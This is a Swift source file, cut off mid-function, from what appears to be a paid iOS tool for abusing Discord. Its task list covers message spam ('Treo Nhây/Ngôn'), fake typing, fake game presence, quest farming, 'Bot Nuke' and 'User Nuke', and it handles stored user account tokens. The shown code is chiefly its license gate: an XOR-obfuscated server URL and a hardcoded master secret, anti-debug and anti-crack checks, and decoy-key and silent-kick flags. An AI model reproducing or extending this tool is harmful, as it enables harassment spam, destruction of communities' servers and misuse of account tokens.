import SwiftUI
import Foundation
import Security
import AVFoundation
import CoreMedia
import AudioToolbox
import UniformTypeIdentifiers
import UIKit
import CryptoKit
import MediaPlayer
import Darwin
import MachO
import Network
import UserNotifications

// ==========================================
// MARK: - DOCUMENT PICKER
// ==========================================
struct DocumentPicker: UIViewControllerRepresentable {
    let contentTypes: [UTType]
    var allowsMultipleSelection: Bool = false
    let onPick: (URL) -> Void
    var onPickMultiple: (([URL]) -> Void)? = nil
    let onCancel: (() -> Void)?
    init(contentTypes: [UTType] = [.item], allowsMultipleSelection: Bool = false, onPick: @escaping (URL) -> Void = { _ in }, onPickMultiple: (([URL]) -> Void)? = nil, onCancel: (() -> Void)? = nil) {
        self.contentTypes = contentTypes; self.allowsMultipleSelection = allowsMultipleSelection; self.onPick = onPick; self.onPickMultiple = onPickMultiple; self.onCancel = onCancel
    }
    func makeCoordinator() -> Coordinator { Coordinator(self) }
    func makeUIViewController(context: Context) -> UIDocumentPickerViewController {
        let p = UIDocumentPickerViewController(forOpeningContentTypes: contentTypes, asCopy: true)
        p.allowsMultipleSelection = allowsMultipleSelection; p.delegate = context.coordinator; return p
    }
    func updateUIViewController(_ vc: UIDocumentPickerViewController, context: Context) {}
    final class Coordinator: NSObject, UIDocumentPickerDelegate {
        let parent: DocumentPicker
        init(_ p: DocumentPicker) { parent = p }
        func documentPicker(_ c: UIDocumentPickerViewController, didPickDocumentsAt urls: [URL]) {
            if parent.allowsMultipleSelection, let onPickMultiple = parent.onPickMultiple {
                onPickMultiple(urls)
            } else if let u = urls.first {
                parent.onPick(u)
            }
        }
        func documentPickerWasCancelled(_ c: UIDocumentPickerViewController) { parent.onCancel?() }
    }
}

// ==========================================
// MARK: - KEYCHAIN HELPER
// ==========================================
class KeychainHelper {
    static let standard = KeychainHelper()
    private init() {}

    func save(_ data: Data, service: String, account: String) {
        let deleteQuery = [
            kSecClass: kSecClassGenericPassword,
            kSecAttrService: service,
            kSecAttrAccount: account
        ] as CFDictionary
        SecItemDelete(deleteQuery)

        let addQuery = [
            kSecClass: kSecClassGenericPassword,
            kSecAttrService: service,
            kSecAttrAccount: account,
            kSecValueData: data,
            kSecAttrAccessible: kSecAttrAccessibleAfterFirstUnlock
        ] as CFDictionary
        SecItemAdd(addQuery, nil)
    }

    func read(service: String, account: String) -> Data? {
        let query = [
            kSecAttrService: service,
            kSecAttrAccount: account,
            kSecClass: kSecClassGenericPassword,
            kSecReturnData: true
        ] as CFDictionary
        var result: AnyObject?
        SecItemCopyMatching(query, &result)
        return (result as? Data)
    }

    func delete(service: String, account: String) {
        let query = [
            kSecAttrService: service,
            kSecAttrAccount: account,
            kSecClass: kSecClassGenericPassword
        ] as CFDictionary
        SecItemDelete(query)
    }

    func saveString(_ value: String, forKey key: String) {
        if let data = value.data(using: .utf8) {
            save(data, service: Bundle.main.bundleIdentifier ?? "app", account: key)
        }
    }

    func readString(forKey key: String) -> String? {
        if let data = read(service: Bundle.main.bundleIdentifier ?? "app", account: key) {
            return String(data: data, encoding: .utf8)
        }
        return nil
    }
}

/// Dual-layer persistence: lưu đồng thời UserDefaults và Keychain để không bao giờ bị mất key khi thoát app
final class PersistentStorage {
    static let shared = PersistentStorage()
    private init() {}

    func saveString(_ value: String, forKey key: String) {
        UserDefaults.standard.set(value, forKey: key)
        UserDefaults.standard.synchronize()
        KeychainHelper.standard.saveString(value, forKey: key)
    }

    func readString(forKey key: String) -> String? {
        if let val = UserDefaults.standard.string(forKey: key), !val.isEmpty {
            return val
        }
        if let val = KeychainHelper.standard.readString(forKey: key), !val.isEmpty {
            UserDefaults.standard.set(val, forKey: key)
            UserDefaults.standard.synchronize()
            return val
        }
        return nil
    }

    func delete(forKey key: String) {
        UserDefaults.standard.removeObject(forKey: key)
        UserDefaults.standard.synchronize()
        KeychainHelper.standard.delete(service: Bundle.main.bundleIdentifier ?? "app", account: key)
    }
}

// ==========================================
// MARK: - OBFUSCATION & STRING ENCRYPTION
// ==========================================
extension ModuleSealShards {
    static let app: [UInt8] = [0x92, 0x1D, 0x6F, 0xA8, 0x34, 0xC7, 0x50, 0xE3]
}

enum Obfuscator {
    private static let salt: [UInt8] = [0x5A, 0x8C, 0x3F, 0x1E, 0x9B, 0x72, 0x4D, 0x61]

    static func reveal(_ bytes: [UInt8]) -> String {
        var out = [UInt8]()
        out.reserveCapacity(bytes.count)
        for (i, b) in bytes.enumerated() {
            out.append(b ^ salt[i % salt.count])
        }
        return String(bytes: out, encoding: .utf8) ?? ""
    }
}

enum AppSecrets {
    // Encrypted baseURL
    static let baseURL: [UInt8] = [0x32, 0xf8, 0x4b, 0x6e, 0xe8, 0x48, 0x62, 0x4e, 0x31, 0xe9, 0x46, 0x30, 0xf5, 0x03, 0x39, 0x00, 0x3c, 0xea, 0x0f, 0x2f, 0xb5, 0x05, 0x22, 0x13, 0x31, 0xe9, 0x4d, 0x6d, 0xb5, 0x16, 0x28, 0x17]
    // Encrypted Master Secret
    static let masterSecret: [UInt8] = [0x0b, 0xd8, 0x60, 0x68, 0xa9, 0x2d, 0x1e, 0x24, 0x19, 0xd3, 0x06, 0x7c, 0xa3, 0x14, 0x7f, 0x00, 0x6e, 0xef, 0x08, 0x7b, 0xaa, 0x16, 0x78, 0x00, 0x62, 0xee, 0x0c, 0x7d, 0xad, 0x17, 0x74, 0x07, 0x68, 0xed, 0x0b, 0x7a, 0xac, 0x10, 0x7c, 0x04, 0x62, 0xea]
}

// ==========================================
// MARK: - SECURITY GUARD & ANTI-CRACK ENGINE
// ==========================================
final class SecurityGuard: @unchecked Sendable {
    static let shared = SecurityGuard()

    private(set) var isCompromised = false
    private var sessionToken: String? = nil
    private var ephemeralKey: String? = nil
    private var sessionExp: Double = 0
    private let lock = NSLock()

    private init() {}

    var currentSessionToken: String? {
        lock.lock()
        defer { lock.unlock() }
        return sessionExp > Date().timeIntervalSince1970 ? sessionToken : nil
    }

    var currentEphemeralKey: String? {
        lock.lock()
        defer { lock.unlock() }
        return sessionExp > Date().timeIntervalSince1970 ? ephemeralKey : nil
    }

    func markCompromised(reason: String) {
        lock.lock()
        isCompromised = true
        sessionToken = nil
        ephemeralKey = nil
        sessionExp = 0
        lock.unlock()
        AppEndpoints.clear()
        PersistentStorage.shared.delete(forKey: "QT_CachedSessionToken")
    }

    func clearSession() {
        lock.lock()
        sessionToken = nil
        ephemeralKey = nil
        sessionExp = 0
        isCompromised = false
        lock.unlock()
        PersistentStorage.shared.delete(forKey: "QT_CachedSessionToken")
    }

    /// Không nạp phiên từ ổ đĩa (RAM-only — bắt buộc xác thực live với Cloudflare)
    func purgeLegacyDiskCache() {
        PersistentStorage.shared.delete(forKey: "QT_CachedSessionToken")
        UserDefaults.standard.removeObject(forKey: "QT_CachedRemoteConfig")
        UserDefaults.standard.synchronize()
    }

    private static func decodeBase64Flexible(_ str: String) -> Data? {
        if let d = Data(base64Encoded: str) { return d }
        var normalized = str
            .replacingOccurrences(of: "-", with: "+")
            .replacingOccurrences(of: "_", with: "/")
        let rem = normalized.count % 4
        if rem > 0 {
            normalized += String(repeating: "=", count: 4 - rem)
        }
        return Data(base64Encoded: normalized)
    }

    /// Xác thực và lưu Session Token + Khóa động Lớp 4 từ server (CHỈ LƯU TRONG RAM)
    func updateSessionToken(_ token: String, ephemeralKey newEph: String? = nil) -> Bool {
        let parts = token.components(separatedBy: ".")
        guard parts.count == 2,
              let payloadData = Self.decodeBase64Flexible(parts[0]),
              let payloadObj = try? JSONSerialization.jsonObject(with: payloadData) as? [String: Any],
              let mid = payloadObj["mid"] as? String,
              let expRaw = (payloadObj["exp"] as? NSNumber)?.doubleValue else {
            return false
        }

        let secret = Obfuscator.reveal(AppSecrets.masterSecret)
        let expectedSig = SecureAPIClient.hmacHex(parts[0], secret: secret)
        guard parts[1].lowercased() == expectedSig.lowercased() else {
            return false
        }

        guard mid == MachineID.get() else {
            return false
        }

        let expSec = expRaw > 100_000_000_000 ? (expRaw / 1000.0) : expRaw
        guard expSec > Date().timeIntervalSince1970 else {
            return false
        }

        lock.lock()
        sessionToken = token
        if let eph = newEph, !eph.isEmpty {
            ephemeralKey = eph
        }
        sessionExp = expSec
        isCompromised = false
        lock.unlock()
        return true
    }

    /// Kiểm tra quyền thực thi lõi (RAM-only + Anti-Debug)
    func verifyExecutionPermit() -> Bool {
        if AppIntegrityAuditor.shared.isDebuggerAttached() {
            markCompromised(reason: "debugger_attached")
            return false
        }

        lock.lock()
        defer { lock.unlock() }

        if isCompromised { return false }
        guard let token = sessionToken, sessionExp > Date().timeIntervalSince1970 else { return false }

        let parts = token.components(separatedBy: ".")
        guard parts.count == 2 else { return false }

        return true
    }
}

// ==========================================
// MARK: - SECURE TRANSPORT & ENCRYPTED CLIENT
// ==========================================
final class SecureAPIClient {
    static let shared = SecureAPIClient()
    private let session: URLSession

    var baseURL: String {
        Obfuscator.reveal(AppSecrets.baseURL)
    }

    private var secret: String {
        Obfuscator.reveal(AppSecrets.masterSecret)
    }

    private init() {
        let cfg = URLSessionConfiguration.ephemeral
        cfg.timeoutIntervalForRequest = 12
        cfg.timeoutIntervalForResource = 15
        session = URLSession(configuration: cfg)
    }

    static func hmacHex(_ str: String, secret: String) -> String {
        let key = SymmetricKey(data: Data(secret.utf8))
        let code = HMAC<SHA256>.authenticationCode(for: Data(str.utf8), using: key)
        return code.map { String(format: "%02x", $0) }.joined()
    }

    private func deriveKey(seed: String) -> SymmetricKey {
        let hash = SHA256.hash(data: Data(seed.utf8))
        return SymmetricKey(data: hash)
    }

    func sendEncryptedRequest<T: Decodable>(
        endpoint: String,
        bodyDict: [String: Any],
        requireLayer4Proof: Bool = false,
        extraHeadersBuilder: ((String, String) -> [String: String])? = nil
    ) async throws -> T {
        let ts = String(Int(Date().timeIntervalSince1970))
        let nonce = UUID().uuidString.replacingOccurrences(of: "-", with: "").lowercased()

        var finalBody = bodyDict
        var layer4HeaderProof: String? = nil
        if requireLayer4Proof {
            let sTok = SecurityGuard.shared.currentSessionToken ?? ""
            let ephKey = SecurityGuard.shared.currentEphemeralKey ?? ""
            finalBody["session_token"] = sTok
            if !ephKey.isEmpty {
                layer4HeaderProof = SecureAPIClient.hmacHex("\(endpoint):\(nonce):\(ts):\(MachineID.get())", secret: ephKey)
            }
        }

        let clientKey = deriveKey(seed: "\(secret):\(nonce):\(ts)")
        guard JSONSerialization.isValidJSONObject(finalBody) else {
            throw NSError(domain: "Security", code: 400, userInfo: [NSLocalizedDescriptionKey: "Dữ liệu yêu cầu không hợp lệ."])
        }
        let jsonData = try JSONSerialization.data(withJSONObject: finalBody)
        let sealedBox = try AES.GCM.seal(jsonData, using: clientKey)
        guard let combined = sealedBox.combined else {
            throw NSError(domain: "Security", code: 500, userInfo: [NSLocalizedDescriptionKey: "Encryption error"])
        }
        let payloadBase64 = combined.base64EncodedString()
        let sig = SecureAPIClient.hmacHex("\(payloadBase64):\(nonce):\(ts)", secret: secret)

        let envelope: [String: Any] = [
            "payload": payloadBase64,
            "nonce": nonce,
            "ts": ts,
            "sig": sig
        ]

        guard let url = URL(string: "\(baseURL)\(endpoint)") else {
            throw NSError(domain: "Network", code: 400, userInfo: [NSLocalizedDescriptionKey: "Invalid URL"])
        }
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        if let proof = layer4HeaderProof {
            req.setValue(proof, forHTTPHeaderField: "X-QT-Proof")
        }
        if let extraBuilder = extraHeadersBuilder {
            for (hk, hv) in extraBuilder(nonce, ts) {
                req.setValue(hv, forHTTPHeaderField: hk)
            }
        }
        req.httpBody = try JSONSerialization.data(withJSONObject: envelope)

        let (data, res) = try await session.data(for: req)
        let statusCode = (res as? HTTPURLResponse)?.statusCode ?? 500

        // Thử giải mã envelope AES-GCM ngay cả khi HTTP 4xx (trường hợp worker trả về valid:false / cracked:true / expired:true kèm 403/404)
        if let serverEnvelope = try? JSONSerialization.jsonObject(with: data) as? [String: Any],
           let respPayload = serverEnvelope["payload"] as? String,
           let respSig = serverEnvelope["sig"] as? String {

            let expectedRespSig = SecureAPIClient.hmacHex("\(respPayload):\(nonce)", secret: secret)
            guard respSig.lowercased() == expectedRespSig.lowercased() else {
                throw NSError(domain: "Security", code: 403, userInfo: [NSLocalizedDescriptionKey: "Chữ ký bảo mật không khớp. Gói tin bị can thiệp."])
            }

            let respKey = deriveKey(seed: "\(secret):resp:\(nonce):\(ts)")
            guard let combinedRespData = Data(base64Encoded: respPayload) else {
                throw NSError(domain: "Security", code: 500, userInfo: [NSLocalizedDescriptionKey: "Base64 decode failed"])
            }
            let respBox = try AES.GCM.SealedBox(combined: combinedRespData)
            let decryptedData = try AES.GCM.open(respBox, using: respKey)
            if let decoded = try? JSONDecoder().decode(T.self, from: decryptedData) {
                return decoded
            }
            if let errObj = try? JSONSerialization.jsonObject(with: decryptedData) as? [String: Any],
               let errMsg = errObj["error"] as? String {
                let dom = (400...499).contains(statusCode) ? "LicenseRejected" : "Security"
                throw NSError(domain: dom, code: statusCode, userInfo: [NSLocalizedDescriptionKey: errMsg])
            }
        }

        // Nếu server trả về JSON dạng thường
        if (200...299).contains(statusCode), let plainObj = try? JSONDecoder().decode(T.self, from: data) {
            return plainObj
        }
        if (400...499).contains(statusCode) {
            if let obj = try? JSONSerialization.jsonObject(with: data) as? [String: Any],
               (obj["cracked"] as? Bool == true || obj["expired"] as? Bool == true),
               let plainObj = try? JSONDecoder().decode(T.self, from: data) {
                return plainObj
            }
            if let errObj = try? JSONSerialization.jsonObject(with: data) as? [String: Any],
               let errMsg = (errObj["error"] as? String) ?? (errObj["message"] as? String) {
                throw NSError(domain: "LicenseRejected", code: statusCode, userInfo: [NSLocalizedDescriptionKey: errMsg])
            }
            let rawMsg = String(data: data, encoding: .utf8)?.trimmingCharacters(in: .whitespacesAndNewlines)
            let msg = (rawMsg?.isEmpty == false) ? rawMsg! : "Key không tồn tại hoặc đã bị xóa (HTTP \(statusCode))."
            throw NSError(domain: "LicenseRejected", code: statusCode, userInfo: [NSLocalizedDescriptionKey: msg])
        }
        if let errObj = try? JSONSerialization.jsonObject(with: data) as? [String: Any],
           let errMsg = (errObj["error"] as? String) ?? (errObj["message"] as? String) {
            throw NSError(domain: "Network", code: statusCode, userInfo: [NSLocalizedDescriptionKey: errMsg])
        }

        let msg = String(data: data, encoding: .utf8) ?? "HTTP Error \(statusCode)"
        throw NSError(domain: "Network", code: statusCode, userInfo: [NSLocalizedDescriptionKey: msg])
    }
}

// ==========================================
// MARK: - REMOTE CONFIG (từ Cloudflare Worker — RAM-ONLY, ZERO DISCORD API TRONG APP)
// ==========================================
struct ConfigResponse: Codable {
    let valid: Bool?
    let restrictedMode: Bool?
    let customDieMessage: String?
    let createdAt: Double?
    let expiresAt: Double?
    let assets: RemoteAssetsDTO?
    let config: RemoteConfigDTO?
    let sessionToken: String?
    let ephemeralKey: String?
    let error: String?
    let cracked: Bool?
    let expired: Bool?
    let allowedFeatures: [String]?
    let allowedFeaturesLabel: String?
    let keyLocked: Bool?
    let silentKick: Bool?
    let otaUpdate: RemoteOtaManifestDTO?
    let uiBundleRoute: String?
    let decoyKey: Bool?
    let decoyNotifyTitle: String?
    let decoyNotifyBody: String?
    let decoyNotifyCount: Int?

    enum CodingKeys: String, CodingKey {
        case valid, assets, config, error, cracked, expired
        case restrictedMode = "restricted_mode"
        case customDieMessage = "custom_die_message"
        case createdAt = "created_at"
        case expiresAt = "expires_at"
        case sessionToken = "session_token"
        case ephemeralKey = "ephemeral_key"
        case allowedFeatures = "allowed_features"
        case allowedFeaturesLabel = "allowed_features_label"
        case keyLocked = "key_locked"
        case silentKick = "silent_kick"
        case otaUpdate = "ota_update"
        case uiBundleRoute = "ui_bundle_route"
        case decoyKey = "decoy_key"
        case decoyNotifyTitle = "decoy_notify_title"
        case decoyNotifyBody = "decoy_notify_body"
        case decoyNotifyCount = "decoy_notify_count"
    }
}

/// Chỉ giữ CDN hiển thị ảnh trong RAM khi key đã xác thực; toàn bộ API chức năng nằm tách biệt trong RemoteFeatureVault theo từng chức năng.
struct AppEndpoints {
    static var cdnAvatars = ""
    static var cdnIcons = ""
    static var cdnAppIcons = ""

    static func applyAssets(_ assets: RemoteAssetsDTO?) {
        guard let a = assets else { return }
        if let av = a.cdn_avatars, !av.isEmpty { cdnAvatars = av }
        if let ic = a.cdn_icons, !ic.isEmpty { cdnIcons = ic }
        if let aic = a.cdn_app_icons, !aic.isEmpty {
            cdnAppIcons = aic
        } else if !cdnIcons.isEmpty && cdnAppIcons.isEmpty {
            cdnAppIcons = cdnIcons.replacingOccurrences(of: "/icons", with: "/app-icons")
        }
    }

    static func applyCDN(avatars: String?, icons: String?) {
        if let av = avatars, !av.isEmpty { cdnAvatars = av }
        if let ic = icons, !ic.isEmpty {
            cdnIcons = ic
            if cdnAppIcons.isEmpty {
                cdnAppIcons = ic.replacingOccurrences(of: "/icons", with: "/app-icons")
            }
        }
    }

    static func clear() {
        cdnAvatars = ""
        cdnIcons = ""
        cdnAppIcons = ""
        RemoteFeatureVault.shared.clearAllFunctionalData()
        UserDefaults.standard.removeObject(forKey: "QT_CachedRemoteConfig")
        UserDefaults.standard.synchronize()
    }
}

// ==========================================
// MARK: - MACHINE ID (dùng chung)
// ==========================================
enum MachineID {
    private static let k = "QT_MachineID_v3"

    static func get() -> String {
        if let saved = PersistentStorage.shared.readString(forKey: k), !saved.isEmpty {
            return saved
        }
        let vendor = UIDevice.current.identifierForVendor?.uuidString ?? UUID().uuidString
        let model = UIDevice.current.model
        let raw = "\(vendor)-\(model)-QTApp"
        let hash = SHA256.hash(data: Data(raw.utf8))
        let newID = hash.compactMap { String(format: "%02x", $0) }.joined()
        PersistentStorage.shared.saveString(newID, forKey: k)
        return newID
    }
}

// ==========================================
// MARK: - CONFIG CLIENT
// ==========================================
final class ConfigAPIClient {
    static let shared = ConfigAPIClient()
    var baseURL: String { SecureAPIClient.shared.baseURL }

    func fetchConfig(key: String) async throws -> ConfigResponse {
        let report = AppIntegrityAuditor.shared.collectReport()
        return try await SecureAPIClient.shared.sendEncryptedRequest(
            endpoint: "/config",
            bodyDict: [
                "license_key": key,
                "machine_id": MachineID.get(),
                "integrity": report.payload,
                "install_info": InstalledAppSignatureInfo.current().payload
            ]
        )
    }

    func authorizeFeature(key: String, feature: FeatureScope) async throws -> FeatureAuthResponse {
        let report = AppIntegrityAuditor.shared.collectReport()
        return try await SecureAPIClient.shared.sendEncryptedRequest(
            endpoint: "/feature-auth",
            bodyDict: [
                "license_key": key,
                "machine_id": MachineID.get(),
                "feature": feature.rawValue,
                "integrity": report.payload
            ],
            requireLayer4Proof: true
        )
    }

    func uploadGameAsset(key: String, imageBase64: String) async throws -> GameAssetUploadResponse {
        let report = AppIntegrityAuditor.shared.collectReport()
        return try await SecureAPIClient.shared.sendEncryptedRequest(
            endpoint: "/game-asset",
            bodyDict: [
                "license_key": key,
                "machine_id": MachineID.get(),
                "image_b64": imageBase64,
                "integrity": report.payload
            ],
            requireLayer4Proof: true
        )
    }

    func syncTokenStatuses(key: String, entries: [TokenStatusEntryDTO], clientTampered: Bool = false) async -> TokenStatusSyncResponse? {
        guard !entries.isEmpty else { return nil }
        let report = AppIntegrityAuditor.shared.collectReport()
        let body: [String: Any] = [
            "license_key": key,
            "machine_id": MachineID.get(),
            "client_tampered": clientTampered || report.tampered,
            "entries": entries.map { $0.asDictionary() },
            "integrity": report.payload
        ]
        return try? await SecureAPIClient.shared.sendEncryptedRequest(
            endpoint: "/token-status",
            bodyDict: body,
            requireLayer4Proof: false
        )
    }
}

// ==========================================
// MARK: - MODELS
// ==========================================
struct DiscordUser: Codable {
    let id, username: String
    let globalName: String?
    let avatar: String?

    enum CodingKeys: String, CodingKey {
        case id, username, avatar
        case globalName = "global_name"
    }
}

struct TokenInfo: Identifiable, Codable, Equatable {
    var id = UUID()
    let token: String
    var userId, username: String
    var avatarHash: String?
    var isValid: Bool
    var statusNote: String? = nil
    var avatarURL: URL? {
        guard let h = avatarHash, !AppEndpoints.cdnAvatars.isEmpty else { return nil }
        return URL(string: "\(AppEndpoints.cdnAvatars)/\(userId)/\(h).png?size=128")
    }
}

struct Guild: Codable, Identifiable, Hashable { let id, name: String; let icon: String? }
struct Channel: Codable, Identifiable, Hashable {
    let id: String; let name: String?; let type: Int; let position: Int?; let parentId: String?
    var isSendableText: Bool { type == 0 || type == 5 }
    var isCategory: Bool { type == 4 }
    var isVoice: Bool { type == 2 || type == 13 }
    var displayName: String { name ?? "không tên" }
}
struct ParsedMessage: Identifiable, Hashable { let id = UUID(); let body: String }

enum SpamMode: String, CaseIterable, Identifiable, Hashable {
    case treoNhay = "treo_nhay"
    case treoNgon = "treo_ngon"

    var id: String { rawValue }

    var displayName: String {
        switch self {
        case .treoNhay: return "Treo Nhây"
        case .treoNgon: return "Treo Ngôn"
        }
    }

    var shortBadge: String {
        switch self {
        case .treoNhay: return "NHÂY"
        case .treoNgon: return "NGÔN"
        }
    }

    var symbolName: String {
        switch self {
        case .treoNhay: return "paperplane.fill"
        case .treoNgon: return "doc.text.fill"
        }
    }

    var accentColors: [Color] {
        switch self {
        case .treoNhay:
            return [Color(red: 0.28, green: 0.39, blue: 0.98), Color(red: 0.16, green: 0.67, blue: 0.96)]
        case .treoNgon:
            return [Color(red: 0.49, green: 0.25, blue: 0.96), Color(red: 0.84, green: 0.24, blue: 0.68)]
        }
    }

    var tintColor: Color {
        switch self {
        case .treoNhay: return .indigo
        case .treoNgon: return .purple
        }
    }
}

struct BuiltSpamMessage {
    let content: String
    let requestedLines: Int
    let actualLines: Int
    let scalarCount: Int
    let maxChars: Int
    let wasTruncated: Bool
}

// ==========================================
// MARK: - MULTI-TASK COORDINATOR (CHẠY SONG SONG ĐA NHIỆM & CHỐNG XUNG ĐỘT TỪ CLOUDFLARE)
// ==========================================
enum RunningTaskGroup: String, CaseIterable, Identifiable, Hashable {
    case spam = "spam"
    case fakeTyping = "fake_typing"
    case music = "music"
    case voice = "voice"
    case fakeGame = "fake_game"
    case autoQuest = "auto_quest"
    case botNuke = "bot_nuke"
    case userNuke = "user_nuke"

    var id: String { rawValue }

    var defaultLabel: String {
        switch self {
        case .spam: return "Spam (Treo Nhây / Ngôn)"
        case .fakeTyping: return "Fake Typing"
        case .music: return "Xả Nhạc / Live Mic"
        case .voice: return "Treo Room 24/7"
        case .fakeGame: return "Fake Game 24/7"
        case .autoQuest: return "Auto Quest Orbs"
        case .botNuke: return "Bot Nuke"
        case .userNuke: return "User Nuke"
        }
    }
}

struct MultiTaskBlockAlert: Identifiable {
    let id = UUID()
    let title: String
    let message: String
    let isLicenseLocked: Bool
    let stopTargetGroups: [RunningTaskGroup]
    let stopButtonTitle: String
}

@MainActor
final class MultiTaskCoordinator: ObservableObject {
    static let shared = MultiTaskCoordinator()

    private struct ActiveEntry {
        let group: RunningTaskGroup
        let label: String
        let requiredScopes: [FeatureScope]
        let startedAt: Date
        let stopHandler: @MainActor () -> Void
    }

    @Published private(set) var activeTasks: [RunningTaskGroup: String] = [:]
    @Published var blockAlert: MultiTaskBlockAlert? = nil

    private var entries: [RunningTaskGroup: ActiveEntry] = [:]

    /// Các nhóm xung đột cứng mặc định (luôn kết hợp với exclusive_groups tải từ Cloudflare)
    private let baselineExclusiveGroups: [[String]] = [
        ["music", "voice"],
        ["bot_nuke", "user_nuke"]
    ]

    var isParallelActive: Bool { activeTasks.count > 1 }

    var activeSummaryText: String {
        let sorted = entries.values.sorted { $0.startedAt < $1.startedAt }
        return sorted.map { $0.label }.joined(separator: " + ")
    }

    func registerActive(
        _ group: RunningTaskGroup,
        label: String,
        requiredScopes: [FeatureScope],
        stopHandler: @escaping @MainActor () -> Void
    ) {
        entries[group] = ActiveEntry(
            group: group,
            label: label,
            requiredScopes: requiredScopes,
            startedAt: entries[group]?.startedAt ?? Date(),
            stopHandler: stopHandler
        )
        syncPublishedTasks()
    }

    func updateLabel(for group: RunningTaskGroup, label: String, requiredScopes: [FeatureScope]? = nil) {
        guard let old = entries[group] else { return }
        entries[group] = ActiveEntry(
            group: old.group,
            label: label,
            requiredScopes: requiredScopes ?? old.requiredScopes,
            startedAt: old.startedAt,
            stopHandler: old.stopHandler
        )
        syncPublishedTasks()
    }

    func unregisterActive(_ group: RunningTaskGroup) {
        if entries.removeValue(forKey: group) != nil {
            syncPublishedTasks()
        }
    }

    func stopGroups(_ groups: [RunningTaskGroup]) {
        for g in groups {
            let handler = entries[g]?.stopHandler
            entries.removeValue(forKey: g)
            handler?()
        }
        syncPublishedTasks()
    }

    func clearAll() {
        entries.removeAll()
        activeTasks.removeAll()
        blockAlert = nil
    }

    private func syncPublishedTasks() {
        activeTasks = Dictionary(uniqueKeysWithValues: entries.map { ($0.key, $0.value.label) })
    }

    private func effectiveExclusiveGroups() -> [[String]] {
        var combined = baselineExclusiveGroups
        if let remote = RemoteFeatureVault.shared.multiTaskConfig()?.exclusive_groups {
            for grp in remote where grp.count >= 2 {
                let norm = grp.map { $0.trimmingCharacters(in: .whitespacesAndNewlines).lowercased() }
                if !combined.contains(where: { Set($0) == Set(norm) }) {
                    combined.append(norm)
                }
            }
        }
        return combined
    }

    private func findConflict(for target: RunningTaskGroup, against others: [RunningTaskGroup]) -> (RunningTaskGroup, String)? {
        let exclusive = effectiveExclusiveGroups()
        let remoteMsgs = RemoteFeatureVault.shared.multiTaskConfig()?.conflict_messages ?? [:]

        for other in others {
            for grp in exclusive {
                if grp.contains(target.rawValue) && grp.contains(other.rawValue) {
                    let k1 = "\(target.rawValue)|\(other.rawValue)"
                    let k2 = "\(other.rawValue)|\(target.rawValue)"
                    let otherName = entries[other]?.label ?? other.defaultLabel
                    let custom = remoteMsgs[k1] ?? remoteMsgs[k2]
                    let msg = custom ?? "Không thể chạy đồng thời \(target.defaultLabel) và \(otherName) vì xung đột tài nguyên hệ thống. Vui lòng dừng \(otherName) trước!"
                    return (other, msg)
                }
            }
        }
        return nil
    }

    /// Kiểm tra nhanh đồng bộ ngay khi bấm nút Bắt Đầu (chặn xung đột cứng & chặn Key chưa mở khóa Chạy Song Song)
    func preflightStart(group: RunningTaskGroup, displayLabel: String) -> Bool {
        let others = entries.keys.filter { $0 != group }
        if others.isEmpty { return true }

        // 1. Luôn kiểm tra xung đột cứng trước (VD: Xả Nhạc <-> Treo Room, Bot Nuke <-> User Nuke)
        if let (conflictGroup, msg) = findConflict(for: group, against: others) {
            let otherLabel = entries[conflictGroup]?.label ?? conflictGroup.defaultLabel
            blockAlert = MultiTaskBlockAlert(
                title: "Xung Đột Chức Năng",
                message: msg,
                isLicenseLocked: false,
                stopTargetGroups: [conflictGroup],
                stopButtonTitle: "Dừng \(otherLabel)"
            )
            return false
        }

        // 2. Bắt buộc Key phải mở khóa quyền Chạy Song Song (multi_task) mới được chạy >= 2 chức năng cùng lúc!
        if !LicenseManager.shared.isFeatureUnlocked(.multiTask) {
            let runningNames = others
                .sorted { (entries[$0]?.startedAt ?? .distantPast) < (entries[$1]?.startedAt ?? .distantPast) }
                .map { entries[$0]?.label ?? $0.defaultLabel }
                .joined(separator: ", ")
            blockAlert = MultiTaskBlockAlert(
                title: "Chạy Song Song Chưa Mở Khóa",
                message: "🔒 Key của bạn chưa mở khóa chức năng Chạy Song Song Đa Nhiệm.\n\nHiện đang chạy: \(runningNames).\nHãy dừng tác vụ đang chạy trước hoặc liên hệ Support để mở khóa Chạy Song Song cho Key!",
                isLicenseLocked: true,
                stopTargetGroups: Array(others),
                stopButtonTitle: "Dừng tác vụ đang chạy"
            )
            return false
        }

        return true
    }

    /// Xác thực trực tiếp quyền Chạy Song Song (multi_task) & chính sách xung đột trên Cloudflare trước khi chạy song song
    func verifyParallelPermissionOnServer(group: RunningTaskGroup, displayLabel: String) async -> Bool {
        let others = entries.keys.filter { $0 != group }
        if others.isEmpty { return true }

        if let (conflictGroup, msg) = findConflict(for: group, against: others) {
            let otherLabel = entries[conflictGroup]?.label ?? conflictGroup.defaultLabel
            blockAlert = MultiTaskBlockAlert(
                title: "Xung Đột Chức Năng",
                message: msg,
                isLicenseLocked: false,
                stopTargetGroups: [conflictGroup],
                stopButtonTitle: "Dừng \(otherLabel)"
            )
            return false
        }

        let ok = await LicenseManager.shared.authorizeFeature(.multiTask)
        guard ok else {
            let runningNames = others.map { entries[$0]?.label ?? $0.defaultLabel }.joined(separator: ", ")
            let msg = LicenseManager.shared.lastFeatureLockMessage
                ?? "🔒 Máy chủ Cloudflare từ chối quyền Chạy Song Song cho Key này.\n\nHiện đang chạy: \(runningNames)."
            blockAlert = MultiTaskBlockAlert(
                title: "Chạy Song Song Chưa Mở Khóa",
                message: msg,
                isLicenseLocked: true,
                stopTargetGroups: Array(others),
                stopButtonTitle: "Dừng tác vụ đang chạy"
            )
            return false
        }

        // Kiểm tra lại chính sách động mới nhất vừa nhận từ Cloudflare
        let cfg = RemoteFeatureVault.shared.multiTaskConfig()
        if cfg?.enabled == false {
            blockAlert = MultiTaskBlockAlert(
                title: "Chạy Song Song Tạm Khóa",
                message: "🚧 Admin đang tạm tắt tính năng Chạy Song Song trên máy chủ Cloudflare.",
                isLicenseLocked: false,
                stopTargetGroups: Array(others),
                stopButtonTitle: "Dừng tác vụ đang chạy"
            )
            return false
        }

        if let (conflictGroup, msg) = findConflict(for: group, against: others) {
            let otherLabel = entries[conflictGroup]?.label ?? conflictGroup.defaultLabel
            blockAlert = MultiTaskBlockAlert(
                title: "Xung Đột Chức Năng",
                message: msg,
                isLicenseLocked: false,
                stopTargetGroups: [conflictGroup],
                stopButtonTitle: "Dừng \(otherLabel)"
            )
            return false
        }

        let maxGroups = max(2, cfg?.max_concurrent_groups ?? 4)
        if others.count + 1 > maxGroups {
